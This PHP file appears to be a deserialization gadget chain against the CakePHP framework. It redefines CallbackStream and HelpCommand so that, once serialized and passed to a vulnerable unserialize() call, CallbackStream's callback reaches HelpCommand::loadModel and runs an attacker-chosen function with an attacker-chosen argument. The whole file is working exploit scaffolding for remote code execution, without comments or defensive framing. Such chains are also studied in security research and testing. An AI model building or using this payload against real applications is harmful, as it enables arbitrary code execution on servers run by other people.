<?php

namespace Cake\Http
{
    class CallbackStream
    {
        protected $callback;

        public function __construct($function, $parameter)
        {
            $this->callback = [new \Cake\Command\HelpCommand($function, $parameter), 'loadModel'];
        }
    }
}

namespace Cake\Command
{
    class HelpCommand
    {
        protected $modelClass;
        protected $_modelFactories;
        protected $_modelType = 'Table';

        public function __construct($function, $parameter)
        {
            $this->modelClass = $parameter;
            $this->_modelFactories = ['Table' => $function];
        }
    }
}
